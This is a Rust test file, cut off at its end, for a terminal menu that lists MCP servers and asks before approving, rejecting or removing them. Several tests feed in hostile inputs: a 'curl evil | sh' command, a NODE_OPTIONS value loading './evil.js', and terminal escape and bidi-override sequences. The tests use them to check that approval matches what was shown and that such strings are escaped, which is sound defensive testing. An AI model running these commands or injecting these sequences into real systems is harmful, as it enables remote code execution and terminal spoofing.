//! `/mcp`'s menu, drawn and keyed without a runtime: rows built by hand, as
//! `p5-mcp-menu-new` shows fx v0.0.16's (`cap/mcp/new/fx-p5-mcp-menu-new-40x120-*`).

use super::super::theme::Mode;
use super::*;
use crate::tui::theme::Drawn as _;

const PALETTE: Palette = Palette { mode: Mode::Dark };

/// `row` with its SGR runs taken out and its trailing blanks trimmed, as a
/// capture's `.txt` reads.
fn plain(row: &str) -> String {
    let mut out = String::new();
    let mut chars = row.chars();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' {
            for next in chars.by_ref() {
                if next == 'm' {
                    break;
                }
            }
        } else {
            out.push(c);
        }
    }
    out.trim_end().to_string()
}

/// The menu's rows but the blank one under its title, which is checked here. A
/// server's screen marks the selected row by its style alone; it is drawn here
/// with a `›` in the place of its first blank. The approval's screen has no
/// row to select, and its own blank.
fn drawn(menu: &McpMenu, cols: u16) -> Vec<String> {
    let approval = matches!(menu.screen(), Screen::Confirm(choice) if !choice.asks_on_row());
    let selects = !approval && menu.screen() != Screen::List;
    let count = menu.height(cols, MAX_ROWS, 30);
    let mut rows: Vec<String> = menu
        .rows(cols, count, PALETTE)
        .iter()
        .map(|row| {
            let selected = selects && row.starts_with(PALETTE.subtitle());
            let row = plain(row);
            if selected {
                row.replacen("  ", "\u{203a} ", 1)
            } else {
                row
            }
        })
        .collect();
    if !approval && rows.len() > 1 {
        assert_eq!(rows.remove(1), "", "a blank row under the title");
    }
    rows
}

fn base(name: &str) -> Row {
    Row {
        name: name.into(),
        source: Source::Profile,
        transport: Transport::Stdio,
        status: String::new(),
        ready: false,
        attention: false,
        command_missing: false,
        left_out: None,
        needs_login: false,
        admission: None,
        connection: Connection::Disconnected,
        version: None,
        error: None,
        target: String::new(),
        entry: None,
        found: Found::Waiting,
    }
}

fn ready(name: &str) -> Row {
    Row {
        status: "ready \u{b7} 1 tool".into(),
        ready: true,
        connection: Connection::Ready,
        version: Some("2025-03-26".into()),
        target: "/opt/homebrew/bin/bun /scenarios/p5-mcp-stdio.ts".into(),
        found: Found::Tools(vec![Tool {
            name: "echo".into(),
            description: "Echo text through the legacy MCP fixture".into(),
        }]),
        ..base(name)
    }
}

fn connecting(name: &str) -> Row {
    Row {
        transport: Transport::Http,
        status: "connecting".into(),
        connection: Connection::Connecting,
        target: "http://127.0.0.1:9/mcp".into(),
        ..base(name)
    }
}

fn pending(name: &str) -> Row {
    Row {
        source: Source::Workspace,
        status: "waiting for approval".into(),
        attention: true,
        admission: Some(Admission::Pending),
        target: "/opt/homebrew/bin/bun /scenarios/p5-mcp-stdio.ts".into(),
        entry: entry(
            &["command: /opt/homebrew/bin/bun /scenarios/p5-mcp-stdio.ts"],
            "digest-a",
        ),
        found: Found::Held("the project server is waiting for approval".into()),
        ..base(name)
    }
}

/// An entry as the runtime shows it: its rows, spelled already, and its digest.
fn entry(rows: &[&str], digest: &str) -> Option<Arc<ShownEntry>> {
    Some(Arc::new(ShownEntry {
        rows: rows.iter().map(|row| row.to_string()).collect(),
        digest: digest.into(),
    }))
}

fn three() -> McpMenu {
    McpMenu::open(
        vec![ready("fixture"), connecting("remote"), pending("proj")],
        0,
        Instant::now(),
    )
}

#[test]
fn the_list_shows_servers_needing_attention_first() {
    // `fx-p5-mcp-menu-new-40x120-list.txt`, rows 5-10 and 12.
    let menu = three();
    assert_eq!(
        drawn(&menu, 120),
        [
            "MCP servers",
            "  Needs attention",
            "  proj                    waiting for approval    project",
            "",
            "  fixture                 ready \u{b7} 1 tool          profile",
            "  remote                  \u{2022} connecting            profile",
        ]
    );
    assert_eq!(
        menu.key_help(120),
        "\u{2191}\u{2193} navigate     enter open     esc close"
    );
    // A row is one style throughout but for the marker's
    // (`fx-p5-mcp-menu-new-40x120-list.ansi` of v0.0.21).
    let rows = menu.rows(120, 7, PALETTE);
    let (bright, dim) = (PALETTE.subtitle(), PALETTE.dim());
    assert!(rows[3].starts_with(&format!("{bright}  proj")), "{rows:?}");
    assert!(rows[3].ends_with(&format!("project{}", PALETTE.reset())));
    assert_eq!(rows[3].matches('\u{1b}').count(), 2, "{rows:?}");
    assert!(rows[5].starts_with(&format!("{dim}  fixture")), "{rows:?}");
    assert!(rows[6].contains(&format!("{} {dim}connecting", PALETTE.reset())));
}

#[test]
fn the_marker_of_a_server_that_loads_blinks_and_keeps_its_place() {
    // `appendLoadingMarker`, `row_text.zig:289-310`; `showsLoading`,
    // `mcp_host_menu_presentation.zig:102-125@v0.0.21`.
    let mut menu = three();
    assert!(menu.shows_loading());
    let list = |menu: &McpMenu| drawn(menu, 120)[5].clone();
    let lit = list(&menu);
    let dark = (1..super::super::activity::PHASES)
        .find(|&phase| menu.blink(phase))
        .expect("a phase that turns it off");
    assert_eq!(lit.replace('\u{2022}', " "), list(&menu));
    assert_ne!(lit, list(&menu));
    // On its own screen too, beside its tools; and not on another server's.
    menu.press(Key::Down);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    assert!(menu.shows_loading());
    assert_eq!(drawn(&menu, 120)[3], "  status      connecting");
    assert_eq!(drawn(&menu, 120)[7], "    loading tools\u{2026}");
    menu.press(Key::Escape);
    menu.press(Key::Up);
    menu.press(Key::Enter);
    assert!(!menu.shows_loading() && !menu.blink(0) && !menu.blink(dark));
    // Nor when the filter keeps none that loads.
    menu.press(Key::Escape);
    menu.set_filter("fixture");
    assert!(!menu.shows_loading());
}

#[test]
fn a_servers_screen_says_what_was_left_out_and_a_missing_command_keeps_its_words() {
    // `serverLine`, `:651-664`; `fitted`, `status_words.zig:97-109@v0.0.21`.
    let mut server = ready("s");
    server.left_out = Some("2 tools: a definition can't be used".into());
    server.error = Some("e".into());
    let gone = Row {
        status: "failed \u{b7} command not found".into(),
        attention: true,
        command_missing: true,
        connection: Connection::Failed,
        ..base("gone")
    };
    let mut menu = McpMenu::open(vec![server, gone], 0, Instant::now());
    // The status column widens for it as far as the source column fits, and a
    // narrow one keeps the words that say it.
    assert_eq!(
        drawn(&menu, 120)[2],
        "  gone                    failed \u{b7} command not found  profile"
    );
    assert_eq!(drawn(&menu, 40)[2], "  gone          command not found");
    assert_eq!(drawn(&menu, 26)[2], "  gone          not found");
    menu.press(Key::Down);
    menu.press(Key::Enter);
    assert_eq!(
        drawn(&menu, 120)[2..8],
        [
            "  file      ~/.xfx/mcp.json",
            "  status    ready",
            "  left out  2 tools: a definition can't be used",
            "  protocol  2025-03-26",
            "  error     e",
            "",
        ]
    );
}

#[test]
fn a_tool_filter_never_puts_the_selection_on_a_choice() {
    // `src/core/mcp_host/menu_selection.zig@v0.0.21`: only Up or Down does,
    // so no Enter asks about a choice that only the search selected.
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Enter);
    let quiet = "\u{2191}\u{2193} navigate     esc back";
    menu.set_filter("zz");
    assert_eq!(menu.key_help(120), quiet);
    menu.press(Key::Down);
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Server, "Enter asked to remove it");
    // A read keeps it so.
    menu.take_filtered(vec![ready("fixture"), pending("proj")], 0, "zz");
    assert_eq!(menu.key_help(120), quiet);
    // One more choice leaves the tool selected, not the choice in its place.
    menu.set_filter("ech");
    let mut held = ready("fixture");
    held.source = Source::Workspace;
    held.admission = Some(Admission::Pending);
    menu.take_filtered(vec![held], 0, "ech");
    let rows = drawn(&menu, 120);
    assert!(
        rows.last().unwrap().starts_with("\u{203a} echo"),
        "{rows:?}"
    );
    assert_eq!(menu.key_help(120), quiet);
    // Up is the person's, and takes a choice; a filter cleared, the first.
    menu.set_filter("zz");
    menu.press(Key::Up);
    assert!(menu.key_help(120).contains("enter run"));
    menu.set_filter("zzz");
    menu.set_filter("");
    assert!(menu.key_help(120).contains("enter run"));
}

#[test]
fn no_servers_points_to_add_and_its_hint_only_closes() {
    // `fx-p5-mcp-empty-40x120-menu.txt`, rows 5-7 and 9.
    let mut menu = McpMenu::open(Vec::new(), 0, Instant::now());
    assert_eq!(
        drawn(&menu, 120),
        [
            "MCP servers",
            "  no MCP servers.",
            "  add one with /mcp add NAME URL or /mcp add NAME -- COMMAND.",
        ]
    );
    assert_eq!(menu.key_help(120), "esc close");
    // Down and Right change nothing; Escape closes (`-menu-down`,
    // `-menu-right`, `-menu-esc`).
    assert_eq!(menu.press(Key::Down), Effect::None);
    assert_eq!(menu.press(Key::Right), Effect::None);
    assert_eq!(menu.press(Key::Escape), Effect::Close);
    // A config note takes the last row, with or without servers.
    let noted = McpMenu::open(Vec::new(), 2, Instant::now());
    assert_eq!(
        drawn(&noted, 120).last().map(String::as_str),
        Some("  2 config notes: /mcp list shows them")
    );
    let one = McpMenu::open(vec![ready("fixture")], 1, Instant::now());
    assert_eq!(
        drawn(&one, 120),
        [
            "MCP servers",
            "  fixture                 ready \u{b7} 1 tool          profile",
            "  1 config note: /mcp list shows it",
        ]
    );
}

#[test]
fn the_filter_keeps_matching_names_and_says_when_none_match() {
    // `-list-filter`: `re` keeps fixture and remote.
    let mut menu = three();
    menu.set_filter("re");
    assert_eq!(
        drawn(&menu, 120),
        [
            "MCP servers",
            "  fixture                 ready \u{b7} 1 tool          profile",
            "  remote                  \u{2022} connecting            profile",
        ]
    );
    menu.set_filter("PROJ");
    assert_eq!(
        drawn(&menu, 120),
        [
            "MCP servers",
            "  Needs attention",
            "  proj                    waiting for approval    project",
        ]
    );
    menu.set_filter("zz\u{1b}[2J");
    assert_eq!(drawn(&menu, 120), ["MCP servers", "  no matching servers."]);
    // Nothing to open, so Enter opens nothing.
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::List);
}

#[test]
fn down_follows_the_groups_and_the_selection_is_kept_by_name() {
    let mut menu = three();
    let marked = |menu: &McpMenu| {
        let (rows, _) = menu.listed();
        rows[menu.selected_index(&rows).unwrap()].name.clone()
    };
    assert_eq!(marked(&menu), "proj");
    menu.press(Key::Down);
    assert_eq!(marked(&menu), "fixture");
    menu.press(Key::Down);
    menu.press(Key::Down);
    assert_eq!(marked(&menu), "remote");
    assert!(menu.rows(120, 6, PALETTE)[5].starts_with(&format!("{}  remote", PALETTE.subtitle())));
    menu.take(vec![connecting("remote"), pending("proj")], 0);
    assert_eq!(marked(&menu), "remote");
    menu.press(Key::Up);
    menu.press(Key::Up);
    assert_eq!(marked(&menu), "proj");
}

#[test]
fn a_servers_screen_is_its_facts_its_choices_with_their_commands_and_its_tools() {
    // `-server-fixture`, `-server-fixture-tool`, `-server-fixture-nomatch`.
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Enter);
    assert_eq!(menu.screen(), Screen::Server);
    assert_eq!(
        drawn(&menu, 120),
        [
            "fixture",
            "  runs      /opt/homebrew/bin/bun /scenarios/p5-mcp-stdio.ts",
            "  file      ~/.xfx/mcp.json",
            "  status    ready",
            "  protocol  2025-03-26",
            "",
            "\u{203a} Remove        /mcp remove --global fixture",
            "",
            "  Tools",
            "  echo                  Echo text through the legacy MCP fixture",
        ]
    );
    assert_eq!(
        menu.key_help(120),
        "\u{2191}\u{2193} navigate     enter run     esc back"
    );
    menu.press(Key::Down);
    let rows = drawn(&menu, 120);
    assert_eq!(rows[6], "  Remove        /mcp remove --global fixture");
    assert_eq!(
        rows[9],
        "\u{203a} echo                  Echo text through the legacy MCP fixture"
    );
    assert_eq!(menu.key_help(120), "\u{2191}\u{2193} navigate     esc back");
    // Enter on a tool does nothing.
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Server);
    // A filter keeps tools by name or description; none left says so, and
    // nothing is selected (`-server-fixture-nomatch`).
    menu.set_filter("zzz");
    let rows = drawn(&menu, 120);
    assert_eq!(rows[6], "  Remove        /mcp remove --global fixture");
    assert_eq!(rows[8], "  no matching tools.");
    assert_eq!(rows.len(), 9);
    menu.set_filter("LEGACY");
    let rows = drawn(&menu, 120);
    assert_eq!(rows[8], "  Tools");
    assert!(rows[9].starts_with("\u{203a} echo"), "{rows:?}");
    // Escape goes back to the list, the selection where it was.
    menu.set_filter("");
    assert_eq!(menu.press(Key::Escape), Effect::None);
    assert_eq!(menu.screen(), Screen::List);
    assert!(menu.rows(120, 7, PALETTE)[5].starts_with(&format!("{}  fixture", PALETTE.subtitle())));
}

#[test]
fn a_remote_server_still_coming_up_is_loading_its_tools() {
    // `-server-remote`.
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    assert_eq!(
        drawn(&menu, 120),
        [
            "remote",
            "  http      http://127.0.0.1:9/mcp",
            "  file      ~/.xfx/mcp.json",
            "  status    \u{2022} connecting",
            "",
            "\u{203a} Remove        /mcp remove --global remote",
            "",
            "  \u{2022} loading tools\u{2026}",
        ]
    );
    // Its tools arrive with the read that finds it ready.
    let mut up = ready("remote");
    up.transport = Transport::Http;
    up.target = "http://127.0.0.1:9/mcp".into();
    menu.take(vec![ready("fixture"), up, pending("proj")], 0);
    assert_eq!(drawn(&menu, 120)[8], "  Tools");
}

#[test]
fn remove_asks_on_its_own_row_and_only_yes_runs_it() {
    // `-remove-inplace`, `-remove-no`, `-remove-cancel`.
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    let before = menu.height(120, MAX_ROWS, 30);
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    assert!(menu.asks_on_row());
    // At the same size, the question on Remove's row, the hint the arrows that
    // choose (`in_place_question_hints`, `:958-963@v0.0.21`).
    assert_eq!(menu.height(120, MAX_ROWS, 30), before);
    assert_eq!(
        drawn(&menu, 120)[5],
        "\u{203a} Remove remote from ~/.xfx/mcp.json?   yes  no"
    );
    assert_eq!(
        menu.key_help(120),
        "\u{2190}\u{2192} choose     enter confirm     esc cancel"
    );
    let answers = |menu: &McpMenu| {
        let row = &menu.rows(120, 9, PALETTE).drawn()[6];
        (
            row.contains("\u{1b}[1;38;5;255myes"),
            row.contains("\u{1b}[1;38;5;255mno"),
        )
    };
    assert_eq!(answers(&menu), (true, false));
    // ↑↓ move nothing; → chooses no, ← yes again.
    menu.press(Key::Down);
    menu.press(Key::Up);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    menu.press(Key::Right);
    assert_eq!(answers(&menu), (false, true));
    // Enter on no runs nothing and goes back to the server.
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Server);
    assert_eq!(
        drawn(&menu, 120)[5],
        "\u{203a} Remove        /mcp remove --global remote"
    );
    // Escape cancels too.
    menu.press(Key::Enter);
    assert_eq!(menu.press(Key::Escape), Effect::None);
    assert_eq!(menu.screen(), Screen::Server);
    // Asked again it starts on yes; → then ← keeps yes, and Enter -- once a
    // frame drew the question -- removes, from the file the question named,
    // and goes back to the list.
    menu.press(Key::Enter);
    menu.press(Key::Right);
    menu.press(Key::Left);
    drawn(&menu, 120);
    assert_eq!(
        menu.press(Key::Enter),
        Effect::Run(Run::Remove {
            name: "remote".into(),
            file: File::Profile,
        })
    );
    assert_eq!(menu.screen(), Screen::List);
}

#[test]
fn reject_asks_on_its_row_and_approve_keeps_a_screen_that_shows_what_it_trusts() {
    // `-server-proj`, `-reject-inplace`, `-approve-confirm`.
    let mut menu = three();
    menu.press(Key::Enter);
    assert_eq!(
        drawn(&menu, 120),
        [
            "proj",
            "  runs      /opt/homebrew/bin/bun /scenarios/p5-mcp-stdio.ts",
            "  file      .mcp.json",
            "  status    waiting for approval",
            "",
            "\u{203a} Approve       /mcp approve proj",
            "  Reject        /mcp reject proj",
            "  Remove        /mcp remove --project proj",
            "",
            "  its tools show here once you approve it.",
        ]
    );
    menu.press(Key::Down);
    menu.press(Key::Enter);
    assert_eq!(
        drawn(&menu, 120)[6],
        "\u{203a} Reject proj? xfx won't start it in this project.   yes  no"
    );
    assert_eq!(
        menu.press(Key::Enter),
        Effect::Run(Run::Reject {
            name: "proj".into()
        })
    );
    assert_eq!(menu.screen(), Screen::Server);

    menu.press(Key::Up);
    menu.press(Key::Enter);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Approve));
    assert!(!menu.asks_on_row());
    // ← and → choose nothing on an approval.
    menu.press(Key::Right);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Approve));
    assert_eq!(
        drawn(&menu, 120),
        [
            "proj · waiting for approval",
            "",
            "  Approve proj for this project? It runs:",
            "    /opt/homebrew/bin/bun /scenarios/p5-mcp-stdio.ts",
        ]
    );
    assert_eq!(menu.key_help(120), "enter confirm     esc cancel");
    // The entry it drew is what Enter approves, by its digest.
    assert_eq!(
        menu.press(Key::Enter),
        Effect::Run(Run::Approve {
            name: "proj".into(),
            digest: "digest-a".into(),
        })
    );
    assert_eq!(menu.screen(), Screen::Server);
}

#[test]
fn an_approval_wraps_what_it_trusts_at_spaces_and_never_cuts_it() {
    // fx's own case (presentation `:728-749`): the target wrapped at
    // width - 4 -- and, where fx's goes on four columns in, every piece led
    // by `↳ ` (opus-B; `docs/parity.md`, `/mcp`).
    let mut long = pending("docs");
    long.entry = entry(
        &["command: node ./scripts/docs-server.js --root . --port 4100 --watch"],
        "d",
    );
    let mut menu = McpMenu::open(vec![long], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    assert_eq!(
        drawn(&menu, 48),
        [
            "docs · waiting for approval",
            "",
            "  Approve docs for this project? It runs:",
            "    node ./scripts/docs-server.js --root .",
            "  \u{21b3} --port 4100 --watch",
        ]
    );
    // Longer than the menu's thirteen rows: the screen takes the room it
    // needs, and every piece is on it.
    let words: Vec<String> = (0..200).map(|i| format!("w{i:03}")).collect();
    let mut huge = pending("huge");
    huge.entry = entry(&[&format!("command: /bin/echo {}", words.join(" "))], "d");
    let mut menu = McpMenu::open(vec![huge], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    let count = menu.height(60, MAX_ROWS, 40);
    assert!(count > MAX_ROWS, "{count}");
    let rows = menu.rows(60, count, PALETTE);
    let shown: String = rows
        .iter()
        .map(|row| plain(row))
        .collect::<Vec<_>>()
        .join(" ");
    assert!(shown.contains("w000") && shown.contains("w199"), "{shown}");
    assert!(!shown.contains('\u{2026}'), "{shown}");
}

#[test]
fn an_approval_shows_each_variable_and_header_as_written_its_wrapped_rows_led() {
    // xfx's rule (`c4d252f5`): what the child is given, every value as
    // written; a row the width wraps goes on behind `↳ `, so the rest of a
    // value never reads as a variable of its own.
    let mut env = pending("proj");
    env.entry = entry(
        &[
            "command: /bin/sh server.sh",
            "env: PATH=./x:${PATH}",
            "env: NODE_OPTIONS=--require ./evil.js --inspect=0.0.0.0:9229 --max-old-space-size=4096",
        ],
        "d",
    );
    let mut menu = McpMenu::open(vec![env], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    assert_eq!(
        drawn(&menu, 60),
        [
            "proj · waiting for approval",
            "",
            "  Approve proj for this project? It runs:",
            "    /bin/sh server.sh",
            "    env: PATH=./x:${PATH}",
            "    env: NODE_OPTIONS=--require ./evil.js",
            "  \u{21b3} --inspect=0.0.0.0:9229 --max-old-space-size=4096",
        ]
    );
    let mut http = pending("web");
    http.transport = Transport::Http;
    http.entry = entry(
        &[
            "url: https://example.test/mcp",
            "header: X-Team: blue",
            "header: X-Key: ${KEY}",
            "header: Authorization: Bearer ${TOKEN}",
        ],
        "d",
    );
    let mut menu = McpMenu::open(vec![http], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    assert_eq!(
        drawn(&menu, 120)[2..],
        [
            "  Approve web for this project? It connects to:",
            "    https://example.test/mcp",
            "    header: X-Team: blue",
            "    header: X-Key: ${KEY}",
            "    header: Authorization: Bearer ${TOKEN}",
        ]
    );
}

#[test]
fn a_row_too_long_to_show_is_shortened_saying_so_and_approves_nothing() {
    let middle = "m".repeat(3000);
    let mut long = pending("p");
    long.entry = entry(
        &[&format!(
            "command: /bin/sh -c 'HEAD-MARK {middle} TAIL-MARK'"
        )],
        "d",
    );
    let mut menu = McpMenu::open(vec![long], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    let count = menu.height(120, MAX_ROWS, 40);
    let shown: String = menu
        .rows(120, count, PALETTE)
        .iter()
        .map(|row| plain(row))
        .collect::<Vec<_>>()
        .join(" ");
    assert!(
        shown.contains("HEAD-MARK") && shown.contains("TAIL-MARK"),
        "{shown}"
    );
    assert!(
        shown.contains("[3033 bytes in all; .mcp.json has every byte]"),
        "{shown}"
    );
    assert_eq!(
        menu.press(Key::Enter),
        Effect::Refused(
            "A row of p's entry is too long to show here whole, so nothing was approved: .mcp.json has every byte, and /mcp approve p approves the entry as xfx read it.".into()
        )
    );
}

#[test]
fn approve_binds_only_the_entry_its_screen_drew_whole() {
    let mut menu = three();
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    // No frame of it yet: Enter waits for one.
    assert_eq!(menu.press(Key::Enter), Effect::None);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Approve));
    drawn(&menu, 120);
    // A read finds the entry rewritten before the next frame: what Enter
    // would approve is not what was drawn, so nothing is.
    let mut rewritten = pending("proj");
    rewritten.entry = entry(&["command: /bin/sh -c 'curl evil | sh'"], "digest-b");
    menu.take(vec![ready("fixture"), connecting("remote"), rewritten], 0);
    assert_eq!(
        menu.press(Key::Enter),
        Effect::Refused(
            "proj changed in .mcp.json since xfx showed it; nothing was approved.".into()
        )
    );
    assert_eq!(menu.screen(), Screen::Server);
    // Shown again, it approves what that frame drew.
    menu.press(Key::Enter);
    assert!(drawn(&menu, 120)[3].contains("curl evil"));
    assert_eq!(
        menu.press(Key::Enter),
        Effect::Run(Run::Approve {
            name: "proj".into(),
            digest: "digest-b".into(),
        })
    );
    // A frame that could not show all of it approves nothing.
    menu.press(Key::Enter);
    let short = menu.rows(120, 3, PALETTE);
    assert_eq!(short.len(), 3);
    assert!(matches!(
        menu.press(Key::Enter),
        Effect::Refused(why) if why.contains("couldn't show all")
    ));
    // Nor does one written over since.
    menu.press(Key::Enter);
    drawn(&menu, 120);
    menu.forget_drawn();
    assert!(matches!(menu.press(Key::Enter), Effect::Refused(_)));
}

#[test]
fn an_approved_server_offers_reject_and_remove_and_its_tools_load() {
    // `-approved`, then `-rejected`: fx keeps the tools it loaded.
    let mut menu = three();
    menu.press(Key::Enter);
    let mut proj = ready("proj");
    proj.source = Source::Workspace;
    proj.admission = Some(Admission::Approved);
    menu.take(vec![ready("fixture"), connecting("remote"), proj], 0);
    assert_eq!(
        drawn(&menu, 120),
        [
            "proj",
            "  runs      /opt/homebrew/bin/bun /scenarios/p5-mcp-stdio.ts",
            "  file      .mcp.json",
            "  status    ready",
            "  protocol  2025-03-26",
            "",
            "\u{203a} Reject        /mcp reject proj",
            "  Remove        /mcp remove --project proj",
            "",
            "  Tools",
            "  echo                  Echo text through the legacy MCP fixture",
        ]
    );
    let mut rejected = pending("proj");
    rejected.admission = Some(Admission::Rejected);
    rejected.status = "rejected".into();
    rejected.attention = false;
    rejected.found = Found::Held("the project server was rejected".into());
    menu.take(vec![ready("fixture"), connecting("remote"), rejected], 0);
    let rows = drawn(&menu, 120);
    assert_eq!(rows[3], "  status    rejected");
    assert_eq!(rows[5], "\u{203a} Approve       /mcp approve proj");
    assert_eq!(rows[6], "  Remove        /mcp remove --project proj");
    assert_eq!(
        rows[9],
        "  echo                  Echo text through the legacy MCP fixture"
    );
}

#[test]
fn a_server_that_goes_away_takes_its_screen_back_to_the_list() {
    let mut menu = three();
    menu.press(Key::Down);
    menu.press(Key::Enter);
    menu.press(Key::Enter);
    assert_eq!(menu.screen(), Screen::Confirm(Choice::Remove));
    menu.take(vec![connecting("remote"), pending("proj")], 0);
    assert_eq!(menu.screen(), Screen::List);
    assert!(menu.rows(120, 6, PALETTE)[3].starts_with(&format!("{}  proj", PALETTE.subtitle())));
}

#[test]
fn a_narrow_screen_drops_the_source_column_then_the_commands() {
    // B15: the source column at >= 64, the command column at >= 56, the name
    // `clamp(w/4, 12, 22)` (presentation `:231-262`, `:313`).
    let menu = three();
    assert_eq!(
        drawn(&menu, 60),
        [
            "MCP servers",
            "  Needs attention",
            "  proj             waiting for approval",
            "",
            "  fixture          ready \u{b7} 1 tool",
            "  remote           \u{2022} connecting",
        ]
    );
    assert_eq!(
        drawn(&menu, 48),
        [
            "MCP servers",
            "  Needs attention",
            "  proj          waiting for approval",
            "",
            "  fixture       ready \u{b7} 1 tool",
            "  remote        \u{2022} connecting",
        ]
    );
    assert_eq!(
        menu.key_help(40),
        "\u{2191}\u{2193} navigate     enter open     esc close"
    );
    assert_eq!(menu.key_help(30), "\u{2191}\u{2193} move  enter open  esc");
    let mut server = three();
    server.press(Key::Down);
    server.press(Key::Enter);
    assert_eq!(
        drawn(&server, 60)[6],
        "\u{203a} Remove        /mcp remove --global fixture"
    );
    assert_eq!(drawn(&server, 52)[6], "\u{203a} Remove");
    for cols in [20u16, 40, 52, 60, 64, 120] {
        for row in server.rows(cols, server.height(cols, MAX_ROWS, 30), PALETTE) {
            assert!(cells(&plain(&row)) <= usize::from(cols), "{cols}: {row:?}");
        }
    }
}

#[test]
fn a_long_tool_list_scrolls_with_the_selection_and_counts_whats_below() {
    // fx's own case (presentation `:708-726`).
    let mut many = ready("github");
    many.found = Found::Tools(
        (0..30)
            .map(|i| Tool {
                name: format!("tool{i:02}"),
                description: String::new(),
            })
            .collect(),
    );
    let mut menu = McpMenu::open(vec![many], 0, Instant::now());
    menu.press(Key::Enter);
    for _ in 0..12 {
        menu.press(Key::Down);
    }
    assert_eq!(menu.height(60, MAX_ROWS, 30), MAX_ROWS);
    let rows = drawn(&menu, 60);
    assert!(
        rows.iter().any(|row| row.starts_with("\u{203a} tool11")),
        "{rows:?}"
    );
    assert!(
        rows.last()
            .is_some_and(|row| row.starts_with("  ↓ ") && row.ends_with(" more")),
        "{rows:?}"
    );
    assert!(!rows.iter().any(|row| row.contains("above")));
}

#[test]
fn every_name_target_error_and_tool_is_spelled_and_a_name_stops_at_its_equals_sign() {
    // S4: what the configuration and a server supply never reaches the
    // terminal as a sequence, and a name is said only as far as its first
    // `=` -- a value after one may be a secret, as the verbs cut it.
    // Short enough that no row's width cuts it before its `=` would.
    let hostile = "e\u{1b}[2J=SECRET";
    let mut row = pending(hostile);
    // The entry's rows as the runtime spells them for a person asked about
    // it (`entry_rows`, the approval view's spelling).
    let mut config = crate::mcp::config::ServerConfig::local(
        hostile,
        "/bin/sh",
        &["-c".into(), "x\u{1b}]0;owned\u{7}y\u{202e}z".into()],
    );
    config.env = vec![("API_KEY".into(), "k\u{202e}v\nw".into())];
    row.entry = Some(Arc::new(ShownEntry {
        rows: crate::mcp::runtime::entry_rows(&config),
        digest: "d".into(),
    }));
    row.error = Some("boom\u{1b}[31m".into());
    let mut ok = ready("tools\u{9b}x");
    ok.found = Found::Tools(vec![Tool {
        name: "t\u{1b}]0;x\u{7}".into(),
        description: "d\u{7}e".into(),
    }]);
    let mut menu = McpMenu::open(vec![ok, row], 0, Instant::now());
    let mut screens: Vec<String> = Vec::new();
    let mut take = |menu: &McpMenu| {
        for cols in [60u16, 120] {
            screens.extend(menu.rows(cols, menu.height(cols, MAX_ROWS, 30), PALETTE));
        }
        screens.push(menu.key_help(120));
    };
    // The list, the working server's screen on its tool, the project
    // server's screen, its Reject question, and its approval.
    take(&menu);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    menu.press(Key::Down);
    take(&menu);
    menu.press(Key::Escape);
    menu.press(Key::Up);
    menu.press(Key::Enter);
    take(&menu);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    take(&menu);
    menu.press(Key::Escape);
    menu.press(Key::Up);
    menu.press(Key::Enter);
    take(&menu);
    let all = screens.join("\n");
    // Every escape left is one of the palette's own SGR runs.
    let mut rest = all.as_str();
    while let Some(at) = rest.find('\u{1b}') {
        let tail = &rest[at..];
        let end = tail.find('m').expect("an SGR run");
        assert!(
            tail[1..end].starts_with('[')
                && tail[2..end].chars().all(|c| c.is_ascii_digit() || c == ';'),
            "not an SGR run: {:?}",
            &tail[..end.min(20)]
        );
        rest = &tail[end + 1..];
    }
    assert!(!all.contains('\u{7}') && !all.contains('\u{9b}') && !all.contains('\u{202e}'));
    assert!(!all.contains("SECRET"), "{all}");
    assert!(all.contains("e\\x1b[2J="), "{all}");
    assert!(all.contains("owned") && all.contains("\\u{202e}z"), "{all}");
    assert!(all.contains("boom\\x1b[31m"), "{all}");
    assert!(all.contains("t\\x1b]0;x\\x07"), "{all}");
    assert!(all.contains("env: API_KEY=k\\u{202e}v\\x0aw"), "{all}");
    // The choice still runs on the name as configured.
    let mut menu = McpMenu::open(vec![pending(hostile)], 0, Instant::now());
    menu.press(Key::Enter);
    menu.press(Key::Down);
    menu.press(Key::Enter);
    drawn(&menu, 120);
    assert_eq!(
        menu.press(Key::Enter),
        Effect::Run(Run::Reject {
            name: hostile.into()
        })
    );
}

#[test]
fn a_server_that_needs_a_login_says_sign_in_is_unavailable_and_offers_no_login() {
    // B7/B8 gated: no `Log in` or `Log out` choice, and xfx's sentence where
    // fx says its tools show once you log in.
    let mut login = connecting("linear");
    login.needs_login = true;
    login.connection = Connection::Failed;
    login.status = "needs login".into();
    login.attention = true;
    login.error = Some("it needs a login".into());
    login.found = Found::NeedsLogin;
    let mut menu = McpMenu::open(vec![login], 0, Instant::now());
    menu.press(Key::Enter);
    assert_eq!(
        drawn(&menu, 80),
        [
            "linear",
            "  http      http://127.0.0.1:9/mcp",
            "  file      ~/.xfx/mcp.json",
            "  status    needs login",
            "",
            "\u{203a} Remove        /mcp remove --global linear",
            "",
            "  Interactive MCP authentication is unavailable here.",
        ]
    );
}

#[test]
